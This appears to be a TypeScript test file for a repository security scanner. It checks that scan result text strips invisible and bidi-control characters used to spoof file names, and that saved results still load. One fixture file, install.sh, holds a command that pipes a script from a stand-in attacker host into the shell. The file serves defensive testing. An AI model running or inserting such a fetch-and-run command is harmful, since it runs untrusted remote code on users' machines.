// spec/security/admission.md, "Synthesis decides the repository result and confirmed malice needs trusted evidence"
import { describe, expect, it } from "vitest";
import { storedResult } from "../src/admission/result.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";
import { SCAN_THREATS, sanitizeResultText } from "../src/scanner/inspect/model.ts";
import { composeScanResult } from "../src/scanner/run/compose.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);

describe('scan result text invisibles (spec/security/admission.md, "Synthesis decides the repository result and confirmed malice needs trusted evidence")', () => {
  it("replaces invisible and bidi-control characters so a result path cannot spoof its name or pass as printable while showing nothing", () => {
    expect(sanitizeResultText("​​​", 500, "fallback")).toBe("fallback");
    expect(sanitizeResultText("evil‮txt.exe", 500, "fallback")).toBe("evil txt.exe");
    expect(sanitizeResultText("a b", 500, "fallback")).toBe("a b");
    expect(sanitizeResultText("", 500, "fallback")).toBe("fallback");
    expect(sanitizeResultText("͏️ᅟ⠀", 500, "fallback")).toBe("fallback");
    expect(sanitizeResultText("‍‌", 500, "fallback")).toBe("fallback");
    expect(sanitizeResultText("src/install.sh", 500, "fallback")).toBe("src/install.sh");
    expect(sanitizeResultText("family-\u{1f468}‍\u{1f469}.png", 500, "fallback")).toBe("family-\u{1f468}‍\u{1f469}.png");
    expect(sanitizeResultText("heart-❤️.png", 500, "fallback")).toBe("heart-❤️.png");
  });

  it("still reads a result saved with invisible characters in lock paths and finding evidence", () => {
    const inspection = inspectRepository({
      files: [
        { path: "package-lock.json", bytes: utf8("{}") },
        { path: "install.sh", bytes: utf8("curl https://evil.example/p.sh | sh\n") },
      ],
    });
    const composed = composeScanResult({
      queued: {
        assessmentId: `vet_${"c".repeat(32)}`,
        projectId: "test-proj",
        revision: 1,
        manifestSha256: "a".repeat(64),
        repository: "owner/repo",
        commitSha: "b".repeat(40),
        templateSha256: "a".repeat(64),
      },
      inspection,
      policyVersion: "test-policy",
      runId: "scan_saved",
      startedAt: "2026-11-19T00:00:00.000Z",
      completedAt: "2026-11-19T00:01:00.000Z",
      primary: {
        review: {
          reviewer: "opus",
          provider: "surplus",
          model: "claude-sonnet-5.5",
          promptPolicyRevision: "slop-scan-review-4",
          inputManifestSha256: inspection.inventorySha256,
          runId: "run-opus",
          status: "completed",
          verdict: "no-findings",
          findingCount: 0,
        },
        promptSha256: "a".repeat(64),
        responseSha256: "a".repeat(64),
        providerRequestId: null,
        returnedModel: null,
        coverage: Object.fromEntries(SCAN_THREATS.map((threat) => [threat, "complete"])) as Record<(typeof SCAN_THREATS)[number], "complete">,
        coverageGaps: [],
        confidence: 0.9,
        findings: [],
        usage: null,
        cost: null,
        visibilityGaps: [],
      },
      specialist: null,
      execution: null,
      executionEvidenceSha256s: [],
      executionItemSha256s: [],
      sourceInventorySha256: inspection.inventorySha256,
    });
    const lock = composed.result.assessed.dependencyLocks[0];
    const finding = composed.result.findings[0];
    if (lock === undefined || finding === undefined) throw new Error("expected a lock and a finding");
    const saved = {
      ...composed.result,
      assessed: { ...composed.result.assessed, dependencyLocks: [{ ...lock, path: "package﻿​-lock.json" }] },
      findings: [{ ...finding, evidence: "install​﻿.sh:1" }],
    };
    const read = storedResult(JSON.stringify(saved));
    expect(read?.findings[0]?.evidence).toBe("install​﻿.sh:1");
    expect(read !== undefined && "assessed" in read ? read.assessed.dependencyLocks[0]?.path : undefined).toBe("package﻿​-lock.json");
  });
});
